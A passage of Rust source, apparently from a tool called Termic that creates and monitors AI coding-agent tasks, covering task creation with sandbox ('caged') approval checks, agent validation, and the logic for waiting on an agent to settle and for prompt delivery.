            Some(p) => p,
            None => return fail(ErrorCode::NotFound, format!("no project named \"{pname}\"")),
        },
        // --from without --project: the worktree's repo names the project,
        // not the caller's cwd (a script adopting a worktree can run from
        // anywhere).
        (None, None, None) => match from.as_deref() {
            Some(wt) => match resolve_project_for_worktree(&projects, host, wt) {
                Ok(p) => p,
                Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
            },
            None => match resolve_project_for_new(&projects, &tasks, host, cwd.as_deref()) {
                Ok(p) => p,
                Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
            },
        },
    };
    // A server project's task is made by the desktop like any other (its
    // worktree through `exec`, then `task_put`, task_create_sync); only
    // adopting a worktree or a PR checkout are not done on a box yet.
    if proj.server.is_some() && (from.is_some() || pr.is_some()) {
        return fail(ErrorCode::Unsupported, format!("project \"{}\" is on a server; --from and --pr are not supported there yet", proj.name));
    }
    if proj.non_git && from.is_some() {
        return fail(
            ErrorCode::BadRequest,
            format!("project \"{}\" is a plain folder (non-git); from needs a git worktree", proj.name),
        );
    }
    if proj.non_git && pr.is_some() {
        return fail(
            ErrorCode::BadRequest,
            format!("project \"{}\" is a plain folder (non-git); a pull request review needs a git repository", proj.name),
        );
    }
    if proj.non_git && checkout.is_some() {
        return fail(
            ErrorCode::BadRequest,
            format!("project \"{}\" is a plain folder (non-git); checkout needs a git repository", proj.name),
        );
    }

    let member_paths = if members.is_empty() {
        None
    } else if proj.project_type != crate::ProjectType::Multi {
        let multi: Vec<&str> =
            projects.iter().filter(|p| p.project_type == crate::ProjectType::Multi).map(|p| p.name.as_str()).collect();
        let valid = if multi.is_empty() {
            "no multi-repo project is registered".to_string()
        } else {
            format!("multi-repo projects: {}", multi.join(", "))
        };
        return fail(
            ErrorCode::BadRequest,
            format!("project \"{}\" is not a multi-repo project; --member needs one ({valid})", proj.name),
        );
    } else {
        match resolve_new_members(proj, members) {
            Ok(paths) => Some(paths),
            Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
        }
    };

    // Non-git projects cannot host worktrees (the GUI forces the main
    // checkout for them); an explicit --worktree is an impossible ask,
    // and an unspecified mode is pinned to main HERE, against the
    // disk-read project, so a lagging webview store cannot fall back to
    // a remembered worktree mode. Members are the exception: a plain-folder
    // multi-repo host still worktrees its members (the dialog's
    // `canWorktree`), and naming them means worktrees unless --main says
    // otherwise, never the remembered mode.
    if proj.non_git && member_paths.is_none() && mode.as_deref() == Some("worktree") {
        return fail(
            ErrorCode::BadRequest,
            format!(
                "project \"{}\" is a plain folder (non-git); worktree tasks need git. Use --main or omit the mode.",
                proj.name
            ),
        );
    }
    let mode = match (&member_paths, proj.non_git) {
        (Some(_), _) => Some(if mode.as_deref() == Some("main") { "main" } else { "worktree" }),
        (None, true) => Some("main"),
        (None, false) => mode.as_deref(),
    };
    // Each member's mode is settled here too, from the disk-read project: a
    // webview store that lags a member edit would send a plain folder out
    // as a worktree, and `git branch` fails on it.
    let member_specs = member_paths.as_ref().map(|paths| {
        paths
            .iter()
            .map(|root| {
                let non_git = proj.members.iter().any(|m| &m.root_path == root && m.non_git);
                let member_mode = if mode == Some("main") || non_git { "repo_root" } else { "worktree" };
                serde_json::json!({ "root_path": root, "mode": member_mode })
            })
            .collect::<Vec<_>>()
    });

    // Same-name collision is a clean error naming the existing task,
    // never cleanup (docs/plans/cli.md: task_create_sync's orphan
    // cleanup makes interleaved same-name creates destructive; the
    // webview create lock serializes, this check keeps the error clear).
    if let Some(existing) = crate::task_name_conflict(&tasks, &proj.id, trimmed, None) {
        return fail(
            ErrorCode::Conflict,
            format!("task {}/{} already exists", proj.name, existing.name),
        );
    }

    // Validate the agent against the registry (the project default is
    // what the webview falls back to when None).
    let agents = match caged {
        Some(c) => host.agents_in(&c.caller.profile),
        None => host.agents(),
    };
    let effective_agent = agent.clone().unwrap_or_else(|| proj.default_cli.clone());
    let known = agents.iter().find(|a| a.id == effective_agent && a.kind == "agent");
    match known {
        Some(meta) if meta.disabled => {
            return fail(
                ErrorCode::Unsupported,
                format!("agent \"{effective_agent}\" is disabled in Settings; enable it there or pass a different --agent"),
            );
        }
        None => {
            let mut ids: Vec<&str> = agents
                .iter()
                .filter(|a| a.kind == "agent" && !a.disabled)
                .map(|a| a.id.as_str())
                .collect();
            ids.sort();
            return fail(
                ErrorCode::NotFound,
                format!("unknown agent \"{effective_agent}\" (available: {})", ids.join(", ")),
            );
        }
        Some(meta) if *wait && !meta.work_done => {
            return fail(
                ErrorCode::Unsupported,
                format!(
                    "agent \"{effective_agent}\" has work-done detection disabled, so --wait has no settle signal. Create the task without --wait."
                ),
            );
        }
        // --account names a login store by its Settings name; an unknown
        // one would make the first spawn sign in from scratch.
        // A server keeps its own: asked below.
        Some(meta) if proj.server.is_none() && account.as_deref().is_some_and(|n| meta.account_named(n).is_none()) => {
            return fail(
                ErrorCode::NotFound,
                format!(
                    "agent \"{effective_agent}\" has no account \"{}\" (have: {})",
                    account.as_deref().unwrap_or_default(),
                    meta.accounts.join(", ")
                ),
            );
        }
        // --resume seeds a session id, which only means something to an
        // agent whose registry entry has `resume_id_args` (claude). The
        // capable list is the actionable part; without it the caller is
        // left diffing Settings against the docs.
        Some(meta) if resume.is_some() && !meta.id_resume => {
            let mut ids: Vec<&str> = agents
                .iter()
                .filter(|a| a.kind == "agent" && !a.disabled && a.id_resume)
                .map(|a| a.id.as_str())
                .collect();
            ids.sort();
            return fail(
                ErrorCode::Unsupported,
                format!(
                    "agent \"{effective_agent}\" cannot resume a session by id (agents that can: {})",
                    ids.join(", ")
                ),
            );
        }
        Some(_) => {}
    }

    // `-P` resolves against the LIVE prompt library AFTER the cheap
    // local validations (the handle_tab ordering: a doomed request must
    // not pay a webview round-trip, and error precedence should not
    // diverge between the verbs) and BEFORE the task is created (fail
    // fast: a bad selector must not leave a task behind).
    // A review with no `-P` takes the first prompt tagged "Code review".
    let review_default = match (pr, prompt_ref) {
        (Some(_), None) => match default_review_selector(host) {
            Ok(sel) => Some(sel),
            Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
        },
        _ => None,
    };
    let prompt: Option<String> = match prompt_ref.as_deref().or(review_default.as_deref()) {
        Some(sel) => match resolve_prompt_ref(host, sel, prompt.map(String::as_str)) {
            Ok(p) => Some(p),
            Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
        },
        None => prompt.cloned(),
    };
    let prompt = prompt.as_ref();

    let mut approved_config = Vec::new();
    // the user's "Run setup uncaged" (only offered when setup is never caged).
    let mut setup_uncaged = false;
    // the forced fields as the policy gives them after the ask.
    let mut fresh: Option<ForcedNew> = None;
    // a caged create asks the user here: every cheap check has passed, the
    // prompt text is resolved, and nothing has fetched or touched a worktree.
    if let Some(c) = caged {
        let ask = AskInfo {
            name: trimmed,
            agent: &effective_agent,
            base: base.as_deref(),
            checkout: checkout.as_deref(),
            pr: *pr,
            resume: resume.as_deref(),
            wait: *wait,
            timeout_ms: *timeout_ms,
            prompt: prompt.map(String::as_str),
        };
        // every repo termic's git will run in: the project and each member it cuts.
        let repos: Vec<String> = std::iter::once(proj.root_path.clone()).chain(member_paths.iter().flatten().cloned()).collect();
        match caged_approval(c, &ask, &repos, &projects, id, host, sink) {
            Ok((checked, uncaged)) => (approved_config, setup_uncaged) = (checked, uncaged),
            Err(reply) => return reply,
        }
        match recheck_caged(c, &req.cmd, host) {
            Ok(f) => fresh = Some(f),
            Err(r) => return r.reply(id),
        }
    }

    let account = match (account.as_deref(), proj.server.as_deref()) {
        (Some(n), Some(server)) => match crate::server_projects::account_named(server, &effective_agent, n) {
            Ok(n) => Some(n),
            Err(e) => return fail(ErrorCode::BadRequest, e),
        },
        (n, _) => n.and_then(|n| known.and_then(|m| m.account_named(n))).cloned(),
    };

    // Register delivery interest BEFORE the webview learns the id, so a
    // fast report can never race past us.
    let prompt_id = prompt.as_ref().map(|_| uuid::Uuid::new_v4().simple().to_string());
    if let Some(pid) = &prompt_id {
        host.prompt_reports().expect(pid);
    }

    // The orchestrator this task groups under. Only a task that exists is
    // passed on (by id, since that is what `$TERMIC_TASK_ID` carries): a
    // stale id from another data dir, or an agent guessing, just means no
    // group. Grouping is cosmetic, so it never fails a create.
    let parent_task_id = parent_task
        .as_deref()
        .and_then(|pid| tasks.iter().find(|t| t.id == pid && !t.archived))
        .map(|t| t.id.clone());
    let parent_tab_id = parent_task_id
        .as_ref()
        .and(parent_tab.as_deref())
        .map(str::trim)
        .filter(|s| !s.is_empty());
    let params = serde_json::json!({
        "name": trimmed,
        "parentTaskId": parent_task_id,
        "parentTabId": parent_tab_id,
        "agent": agent,
        "agentArgs": agent_args,
        "mode": mode,
        "base": base,
        "checkout": checkout.as_deref().map(str::trim),
        "from": from,
        "resume": resume,
        "sandbox": sandbox,
        "yolo": yolo,
        // Names may hold spaces and mixed case ("Client A"); the store is
        // keyed by the Settings spelling, so send that one.
        "account": account,
        "projectId": proj.id,
        "open": open,
        "prompt": prompt,
        "promptId": prompt_id,
        "pr": pr,
        "members": member_specs,
    });
    // a caged create: the task id is minted here, and the forced fields ride
    // along both in the params (the webview passes them to `task_create`) and
    // in `CAGED_PENDING` (which `task_create` enforces whatever it was sent).
    let new_task_id = caged.map(|_| uuid::Uuid::new_v4().to_string());
    let mut params = params;
    let pending = match (caged, &new_task_id) {
        (Some(c), Some(tid)) => {
            let f = fresh.as_ref().unwrap_or(c.forced);
            params["newTaskId"] = serde_json::json!(tid);
            // what the webview does with the child's setup. "skip" launches
            // nothing; a launch anyway is refused at spawn (`setup_decision`).
            let setup = match c.setup_run() {
                SetupRun::Caged(_) => "caged",
                SetupRun::NeedsPerson if setup_uncaged => {
                    crate::grant_uncaged_setup(tid, c.setup.iter().map(|(_, s)| s.clone()).collect());
                    "uncaged"
                }
                SetupRun::NeedsPerson => "skip",
                SetupRun::Uncaged => "uncaged",
            };
            params["setup"] = serde_json::json!(setup);
            params["role"] = serde_json::json!(f.role);
            params["blockKeychain"] = serde_json::json!(f.block_keychain);
            params["createdBy"] = serde_json::to_value(&f.created_by).unwrap_or_default();
            Some(PendingGuard::new(tid, CagedPending {
                project_id: proj.id.clone(),
                sandbox: f.sandbox,
                block_keychain: f.block_keychain,
                role: f.role.clone(),
                created_by: f.created_by.clone(),
                config: std::mem::take(&mut approved_config),
                skip_setup: setup == "skip",
            }))
        }
        _ => None,
    };
    // Forward setup output; heartbeat on idle. A dead client cannot
    // cancel the create (it already committed app-side), so emit
    // failures just stop the streaming.
    let mut sink_dead = false;
    let value = {
        let mut on_progress = |p: RpcProgress| {
            if sink_dead {
                return;
            }
            sink_dead = match p {
                RpcProgress::Value(v) => {
                    // The setup script's raw output, or one line of the
                    // creation log the desktop shows (worktree add, copy).
                    let data = v.get("setupOutput").and_then(|d| d.as_str()).map(str::to_string)
                        .or_else(|| v.get("createLine").and_then(|d| d.as_str()).map(|l| format!("{l}\n")));
                    match data {
                        Some(data) => sink.emit(&StreamEvent::setup_output(id, data)).is_err(),
                        None => false,
                    }
                }
                RpcProgress::Idle => sink.emit(&StreamEvent::heartbeat(id)).is_err(),
            };
        };
        host.rpc_stream("new_task", params, NEW_TASK_TIMEOUT, &mut on_progress)
    };
    let value = match value {
        Ok(v) => v,
        Err(e) => {
            if let Some(pid) = &prompt_id {
                host.prompt_reports().forget(pid);
            }
            let (code, msg) = parse_new_error(&e);
            return fail(code, msg);
        }
    };
    let task_id = value
        .get("taskId")
        .and_then(|v| v.as_str())
        .unwrap_or_default()
        .to_string();
    // "spawned" = the default agent tab holds a live PTY. The prompt
    // path folds a failed spawn into the delivery report (exit 9); the
    // promptless --wait path must fail here or an idle dead task would
    // read as quiescent (a false exit 0).
    let spawned = value.get("spawned").and_then(|v| v.as_bool()).unwrap_or(true);

    // Reload: the create committed on disk; summarize the fresh task.
    let (projects, tasks) = host.projects_tasks();
    let Some(task) = tasks.iter().find(|t| t.id == task_id) else {
        if let Some(pid) = &prompt_id {
            host.prompt_reports().forget(pid);
        }
        return fail(
            ErrorCode::Internal,
            "the task was created but could not be read back".into(),
        );
    };
    if let Some(c) = caged {
        // the create went through the webview; what landed on disk decides.
        if let Err(why) = cli_policy::matches_forced(task, &proj.id, fresh.as_ref().unwrap_or(c.forced))
            .and_then(|()| if new_task_id.as_deref() == Some(task_id.as_str()) { Ok(()) } else { Err("the task was stored under another id".into()) })
        {
            dlog(&format!("[cli/caged {}] created {} wrong, stopping it: {why}", c.caller.id, task_id));
            host.kill_task_ptys(&task_id);
            if let Some(pid) = &prompt_id {
                host.prompt_reports().forget(pid);
            }
            return fail(ErrorCode::Internal, format!("{why}; its agent was stopped. Open it in Termic to check it"));
        }
        // `child_within_caller` refused a wider target up front; this catches
        // lists that widened since (a `.termic.yaml` edit, a create path that
        // stored more). `pty_spawn` and `setup_decision` refuse such a child
        // too; say why here.
        let wider = cli_policy::wider_lists(
            c.caller.effective_sandbox_mode(),
            &host.sandbox_lists(c.caller),
            &host.sandbox_lists(task),
        );
        if !wider.is_empty() {
            host.kill_task_ptys(&task_id);
            if let Some(pid) = &prompt_id {
                host.prompt_reports().forget(pid);
            }
            return fail(
                ErrorCode::Unsupported,
                format!(
                    "\"{}\" was created, but its project allows what this task's sandbox does not ({}), so its agent does not start until the user edits its sandbox",
                    task.name,
                    wider.join(", ")
                ),
            );
        }
        host.emit_to(
            &c.caller.profile.window_label(),
            CAGED_CREATED_EVENT,
            serde_json::json!({
                "parentTaskId": c.caller.id,
                "childTaskId": task_id,
                "childName": task.name,
                "projectName": proj.name,
            }),
        );
        // the child is on disk and checked: it counts as live from here, and
        // `task_create` has read its forced fields. Not held through --wait.
        drop(pending);
        drop(c.flight.take());
    }
    let states = host.work_states(std::slice::from_ref(&task_id));
    let summary = summarize(task, &projects, &tasks, states.as_ref(), None);
    let _ = sink.emit(&StreamEvent::created(id, summary.clone()));
    if *open {
        host.raise_window();
    }

    if !*wait {
        // Without --wait the reply lands at spawn. A prompt keeps
        // injecting app-side, UNCONFIRMED by design; --wait is the
        // strong contract (exit 0 = delivered + settled).
        if let Some(pid) = &prompt_id {
            host.prompt_reports().forget(pid);
        }
        return Reply::ok(id, ReplyData::New(proto::NewData { task: summary, wait: None }));
    }

    if !spawned && prompt_id.is_none() {
        return fail(
            ErrorCode::Internal,
            format!(
                "the task was created but its agent never spawned; open {}/{} in Termic",
                summary.project, summary.name
            ),
        );
    }
    let deadline = timeout_ms.map(|ms| Instant::now() + Duration::from_millis(ms));
    let watch = watch_agent(
        host,
        WatchOpts {
            req_id: id,
            task_id: &task_id,
            tab_id: None,
            prompt_id: prompt_id.as_deref(),
            deadline,
            strict_target: false,
            queued: false,
            // A fresh task's only agent is ours, so a done/waiting state
            // IS our turn settling.
            trust_done: true,
        },
        sink,
    );
    match watch {
        Ok(result) => {
            // Refresh the state column so the final object tells the
            // truth about where the agent landed.
            let states = host.work_states(std::slice::from_ref(&task_id));
            let mut summary = summary;
            if let Some(info) = states.as_ref().and_then(|m| m.get(&task_id)) {
                summary.work_state = Some(info.state.clone());
                // Same rule as summarize: only a hydrated entry knows the
                // count. Re-asserting it here would put back the fabricated
                // zero that summarize just declined to state.
                if info.hydrated {
                    summary.open_tabs = Some(info.tabs);
                }
            }
            Reply::ok(id, ReplyData::New(proto::NewData { task: summary, wait: Some(result) }))
        }
        Err(e) => Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
    }
}

// ───────────────────────────── wait ──────────────────────────────────

struct WatchOpts<'a> {
    req_id: &'a str,
    task_id: &'a str,
    /// Some = watch ONE strip tab instead of the task aggregate
    /// (`--tab`, GH #138 part 2): state, queue and capability all read
    /// from that tab's pushed entry, so a sibling tab can neither
    /// satisfy nor stall the wait.
    tab_id: Option<&'a str>,
    /// Some = track our OWN injected prompt: outcome requires confirmed
    /// delivery plus that turn settling, not just any quiet.
    prompt_id: Option<&'a str>,
    deadline: Option<Instant>,
    /// `wait` verb semantics: refuse an inactive or incapable target on
    /// first sight instead of waiting on a signal that cannot come.
    strict_target: bool,
    /// The prompt sits in the agent's message queue behind a running
    /// turn (`send` to a busy agent). The fixed DELIVERY_TIMEOUT does
    /// not apply (a turn can legitimately run for an hour); instead the
    /// watch fails when the QUEUE empties without a delivery report
    /// (a webview reload drops the queue, and with it the prompt).
    queued: bool,
    /// Whether a cached "done"/"waiting" state counts as OUR turn
    /// settling without an observed working edge. True for `new` (a
    /// fresh task's only agent is ours, so any done is ours); false for
    /// `send` (the aggregate is task-level and a SIBLING tab's stale
    /// done badge would read as an instant false exit 0). Without the
    /// shortcut, a missed working edge falls back to the post-delivery
    /// idle grace.
    trust_done: bool,
}

fn outcome_for(state: &str) -> WaitOutcome {
    match state {
        "waiting" => WaitOutcome::NeedsInput,
        _ => WaitOutcome::Done,
    }
}

/// The signal watch_agent actually reads each snapshot: the task
/// aggregate, or one tab's entry under `--tab`. Normalizing here keeps
/// the state machine below identical for both.
struct SignalView {
    state: String,
    queued: u32,
    capable: bool,
}

/// Block until the task's agent is quiescent (settled AND empty queue),
/// riding the webview-pushed cache. Emits state transitions and
/// heartbeats to `sink`; aborts early when the client hangs up.
fn watch_agent(
    host: &dyn CliHost,
    opts: WatchOpts<'_>,
    sink: &mut dyn EventSink,
) -> Result<proto::WaitResult, proto::ErrorBody> {
    let internal = |msg: &str| proto::ErrorBody {
        code: ErrorCode::Internal,
        message: msg.to_string(),
        data: None,
    };
    let cache = host.agent_cache();
    let reports = host.prompt_reports();
    let started = Instant::now();
    let mut awaiting_delivery = opts.prompt_id.is_some();
    let mut delivered_at: Option<Instant> = None;
    let mut last_state: Option<String> = None;
    let mut seen_working = false;
    let mut seen_active = false;
    let mut last_seq = 0u64;
    let mut last_heartbeat = Instant::now();
    // A webview reload replaces the cache wholesale and can transiently
    // push an EMPTY map (before loadAll hydrates); the entry-missing
    // error therefore requires the entry to be CONTINUOUSLY absent for
    // the grace window, never a single bad snapshot mid-wait.
    let mut entry_missing_since: Option<Instant> = None;
    // Same rule for the WATCHED TAB under `--tab`: continuously gone
    // from the pushed strip means it closed.
    let mut tab_missing_since: Option<Instant> = None;
    // Queued sends only: how long the agent's queue has been empty with
    // the agent not working while our delivery report is still missing.
    // Continuously past the grace window = the queue (and our prompt)
    // is gone, most likely a webview reload.
    let mut queue_gone_since: Option<Instant> = None;
    // Queued sends only: how long the agent has been STOPPED FOR INPUT
    // with our prompt still queued behind it. The drain only advances
    // on work-done, so an attention stop strands the queue until a
    // human answers; exit 3 is the honest report (the prompt stays
    // queued and still delivers if they do).
    let mut queue_waiting_since: Option<Instant> = None;

    let cleanup = |awaiting: bool| {
        if awaiting {
            if let Some(pid) = opts.prompt_id {
                reports.forget(pid);
            }
        }
    };

    loop {
        if let Some(d) = opts.deadline {
            if Instant::now() >= d {
                cleanup(awaiting_delivery);
                return Ok(proto::WaitResult {
                    outcome: WaitOutcome::Timeout,
                    state: last_state,
                    detail: None,
                });
            }
        }

        if awaiting_delivery {
            if let Some(pid) = opts.prompt_id {
                match reports.try_take(pid) {
                    Some(Ok(())) => {
                        awaiting_delivery = false;
                        delivered_at = Some(Instant::now());
                        let _ = sink.emit(&StreamEvent::prompt_delivered(opts.req_id));
                    }
                    Some(Err(reason)) => {
                        return Ok(proto::WaitResult {
                            outcome: WaitOutcome::NotDelivered,
                            state: last_state,
                            detail: Some(reason),
                        });
                    }
                    None if !opts.queued && started.elapsed() >= DELIVERY_TIMEOUT => {
                        reports.forget(pid);
                        return Ok(proto::WaitResult {
                            outcome: WaitOutcome::NotDelivered,
                            state: last_state,
                            detail: Some(
                                "no delivery confirmation from the Termic UI (a reload drops the injection)"
                                    .into(),
                            ),
                        });
                    }
                    None => {}
                }
            }
        }

        let snap = cache.snapshot();
        match snap.age {
            None => {
                if started.elapsed() > POPULATE_GRACE {
                    cleanup(awaiting_delivery);
                    return Err(internal(
                        "the Termic UI has not reported agent state (is the app still starting?)",
                    ));
                }
            }
            Some(age) => {
                if let Some(entry) = snap.states.get(opts.task_id) {
                    entry_missing_since = None;
                    // Under --tab the watched signal narrows to ONE strip
                    // tab (GH #138 part 2). A durable tab whose PTY is
                    // not live maps to "inactive": the same meaning as a
                    // task with no agent open, and the same honesty rules
                    // below apply to it unchanged.
                    let view = match opts.tab_id {
                        None => Some(SignalView {
                            state: entry.state.clone(),
                            queued: entry.queued,
                            capable: entry.capable,
                        }),
                        Some(tid) => entry
                            .tab_states
                            .iter()
                            .chain(entry.pane_tab_states.iter())
                            .find(|t| t.id == tid)
                            .map(|t| SignalView {
                                state: if !t.live {
                                    "inactive".into()
                                } else {
                                    t.state.clone().unwrap_or_else(|| "idle".into())
                                },
                                queued: t.queued,
                                capable: t.capable,
                            }),
                    };
                    match view {
                        None => {
                            // The watched tab is gone from the pushed
                            // strip. Same transient-empty-push tolerance
                            // as a missing task entry; continuously
                            // absent means it closed and no signal can
                            // come.
                            if tab_missing_since.get_or_insert_with(Instant::now).elapsed()
                                > POPULATE_GRACE
                            {
                                cleanup(awaiting_delivery);
                                return Err(proto::ErrorBody {
                                    code: ErrorCode::Unsupported,
                                    message:
                                        "the tab went away while waiting (closed, or the task stopped)"
                                            .into(),
                                    data: None,
                                });
                            }
                        }
                        Some(view) => {
                            tab_missing_since = None;
                            if opts.strict_target && last_state.is_none() {
                                // First sight of the target under `wait`.
                                if view.state == "inactive" {
                                    return Err(proto::ErrorBody {
                                        code: ErrorCode::Unsupported,
                                        message: if opts.tab_id.is_some() {
                                            "no agent is running in that tab (open one with `termic tab`, then rerun)".into()
                                        } else {
                                            "no agent is open in this task (open it in Termic, then rerun)"
                                                .to_string()
                                        },
                                        data: None,
                                    });
                                }
                                if !view.capable {
                                    return Err(proto::ErrorBody {
                                        code: ErrorCode::Unsupported,
                                        message: if opts.tab_id.is_some() {
                                            "that tab's agent has work-done detection disabled, there is no settle signal to wait on".into()
                                        } else {
                                            "this task's agent has work-done detection disabled, there is no settle signal to wait on".to_string()
                                        },
                                        data: None,
                                    });
                                }
                            }
                            if last_state.as_deref() != Some(view.state.as_str()) {
                                last_state = Some(view.state.clone());
                                let _ = sink.emit(&StreamEvent::state(opts.req_id, view.state.clone()));
                            }
                            if view.state == "working" {
                                seen_working = true;
                            }
                            if view.state != "inactive" {
                                seen_active = true;
                            }
                            if awaiting_delivery && opts.queued {
                                // The queued prompt's liveness signal: while it
                                // (or anything ahead of it) is queued, or the
                                // agent is mid-turn, the loop is healthy. An
                                // empty queue on a non-working agent with no
                                // delivery report can only mean the queue was
                                // dropped (reload) or the drain's report was
                                // lost; either way delivery cannot be claimed.
                                let queue_alive = view.queued > 0 || view.state == "working";
                                if queue_alive {
                                    queue_gone_since = None;
                                } else if queue_gone_since.get_or_insert_with(Instant::now).elapsed()
                                    > IDLE_SETTLE_GRACE
                                {
                                    cleanup(true);
                                    return Ok(proto::WaitResult {
                                        outcome: WaitOutcome::NotDelivered,
                                        state: Some(view.state.clone()),
                                        detail: Some(
                                            "the queued prompt disappeared before delivery (a Termic reload drops the queue)"
                                                .into(),
                                        ),
                                    });
                                }
                                // The in-flight turn ended asking for INPUT: the
                                // drain advances on work-done only, so nothing
                                // will deliver our prompt until a human answers.
                                // Persisting past the grace, exit 3 is the honest
                                // report; the prompt STAYS queued and delivers if
                                // they unblock the agent later.
                                if view.state == "waiting" && view.queued > 0 {
                                    if queue_waiting_since.get_or_insert_with(Instant::now).elapsed()
                                        > IDLE_SETTLE_GRACE
                                    {
                                        cleanup(true);
                                        return Ok(proto::WaitResult {
                                            outcome: WaitOutcome::NeedsInput,
                                            state: Some(view.state.clone()),
                                            detail: Some(
                                                "the agent stopped for input before the queued prompt could deliver; it stays queued"
                                                    .into(),
                                            ),
                                        });
                                    }
                                } else {
                                    queue_waiting_since = None;
                                }
                            }
                            if !awaiting_delivery {
                                let quiescent = view.state != "working" && view.queued == 0;
                                // A task the webview reports as inactive never
                                // ran here: only count it as "stopped" once we
                                // saw it alive (or gave the spawn a fair grace).
                                let inactive_ok = view.state != "inactive"
                                    || seen_active
                                    || started.elapsed() > IDLE_SETTLE_GRACE;
                                // An agent that VANISHED (tab closed, task
                                // stopped) is not "settled done": exit 0 here
                                // would send a script off to read a RESULT.md
                                // that was never written. Error instead. This
                                // deliberately covers finished-then-closed too:
                                // a done snapshot the watch actually SAW already
                                // returned Done above, so reaching inactive
                                // means done and close coalesced into one push
                                // (the 80ms debounce) and "it finished" cannot
                                // be distinguished from "it was killed mid-turn".
                                // Honesty rule: never claim settled without
                                // evidence.
                                if quiescent && inactive_ok && view.state == "inactive" {
                                    cleanup(awaiting_delivery);
                                    return Err(proto::ErrorBody {
                                        code: ErrorCode::Unsupported,
                                        message: "the agent went away while waiting (tab closed or task stopped)"
                                            .into(),
                                        data: None,
                                    });
                                }
                                let own_prompt_settled = opts.prompt_id.is_none()
                                    || seen_working
                                    || (opts.trust_done
                                        && (view.state == "done" || view.state == "waiting"))
                                    || delivered_at.is_some_and(|t| t.elapsed() > IDLE_SETTLE_GRACE);
                                if quiescent && inactive_ok && own_prompt_settled {
                                    return Ok(proto::WaitResult {
                                        outcome: outcome_for(&view.state),
                                        state: Some(view.state.clone()),
                                        detail: None,
                                    });
                                }
                            }
                        }
                    }
                } else if entry_missing_since.get_or_insert_with(Instant::now).elapsed()
                    > POPULATE_GRACE
                {
                    cleanup(awaiting_delivery);
                    // Archived tasks drop out of the pushed map; say so
                    // instead of blaming the UI.
                    let archived = host
                        .projects_tasks()
                        .1
                        .iter()
                        .find(|t| t.id == opts.task_id)
                        .is_none_or(|t| t.archived);
                    if archived {
                        return Err(internal("the task was archived while waiting"));
                    }
                    return Err(internal("the Termic UI is not reporting this task's state"));
                }
                // Staleness only matters when we KEEP waiting: an
                // already-quiescent answer returned above even if the
                // last push is old (an idle occluded webview is not a
                // dead one). From here on, flips could not reach us.
                if age > CACHE_STALE_AFTER {
                    cleanup(awaiting_delivery);
                    return Err(internal("the Termic UI stopped reporting agent state"));
                }
            }
        }

        if last_heartbeat.elapsed() >= HEARTBEAT_EVERY {
            last_heartbeat = Instant::now();
            if sink.emit(&StreamEvent::heartbeat(opts.req_id)).is_err() {
                // Client hung up mid-wait: stop watching (the task keeps
                // running); the reply write will fail the same way.
                cleanup(awaiting_delivery);
                return Ok(proto::WaitResult {
                    outcome: WaitOutcome::Timeout,
                    state: last_state,
                    detail: Some("client disconnected".into()),
                });
            }
        }

        // Delivery reports don't bump the cache seq, so poll faster
        // while one is pending; otherwise sleep until the next heartbeat
        // is due (cache pushes wake us early), keeping the keepalive
        // cadence tight against the CLI's 30s read timeout. Clamped to
        // the caller's deadline so --timeout never overshoots by a
        // sleep slice.
        let mut slice = if awaiting_delivery {
            CV_SLICE
        } else {
            HEARTBEAT_EVERY
                .saturating_sub(last_heartbeat.elapsed())
                .max(Duration::from_millis(20))
        };
        if let Some(d) = opts.deadline {
            slice = slice
                .min(d.saturating_duration_since(Instant::now()))
                .max(Duration::from_millis(5));
        }
        last_seq = cache.wait_change(last_seq, slice);
    }
}

#[allow(clippy::too_many_arguments)]
fn handle_wait(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
    timeout_ms: Option<u64>,
    tab: Option<&str>,
    sink: &mut dyn EventSink,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t,
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let target = match tab.map(|sel| resolve_tab_selector(host, t, sel)).transpose() {
        Ok(rt) => rt,
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let deadline = timeout_ms.map(|ms| Instant::now() + Duration::from_millis(ms));
    let watch = watch_agent(
        host,
        WatchOpts {
            req_id: id,
            task_id: &t.id,
            tab_id: target.as_ref().map(|rt| rt.id.as_str()),
            prompt_id: None,
            deadline,
            strict_target: true,
            queued: false,
            // `wait` asks "is this TASK (or, with --tab, this tab)
            // quiescent NOW", not "did my turn settle": with no
            // prompt_id the watch's own-turn check short-circuits
            // before trust_done is ever read, so the flag is inert
            // here. Kept true because that states the verb's semantics
            // (any cached done IS the answer); the site where the value
            // is load-bearing is `send` (false: a stale done badge must
            // not settle OUR prompt).
            trust_done: true,
        },
        sink,
    );
    match watch {
        Ok(result) => Reply::ok(
            id,
            ReplyData::Wait(proto::WaitData { task_id: t.id.clone(), result }),
        ),
        Err(e) => Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    }
}

// ───────────────────────────── send ──────────────────────────────────

/// The webview's send_prompt handler makes its DOMAIN failures
/// machine-readable across the string-only RPC error channel with a
/// sentinel prefix: "cli_send:<code>: <human message>". Anything else
/// is a real internal failure.
/// Webview `new_task` failures cross the string-only RPC channel with the
/// `cli_new:<code>:` sentinel (the parse_send_error pattern): the webview
/// classifies Rust's import/create refusals so `--from` misuse comes back
/// as a typed conflict/bad_request instead of a generic Internal.
fn parse_new_error(e: &str) -> (ErrorCode, String) {
    let Some(rest) = e.strip_prefix("cli_new:") else {
        return (ErrorCode::Internal, format!("could not create the task ({e})"));
    };
    let (code, msg) = rest.split_once(':').unwrap_or(("", rest));
    let code = match code {
        "conflict" => ErrorCode::Conflict,
        "bad_request" => ErrorCode::BadRequest,
        "unsupported" => ErrorCode::Unsupported,
        _ => ErrorCode::Internal,
    };
    (code, msg.trim().to_string())
}

fn parse_send_error(e: &str) -> (ErrorCode, String) {
    let Some(rest) = e.strip_prefix("cli_send:") else {
        return (ErrorCode::Internal, format!("could not send the prompt ({e})"));
    };
    let (code, msg) = rest.split_once(':').unwrap_or(("", rest));
    let code = match code {
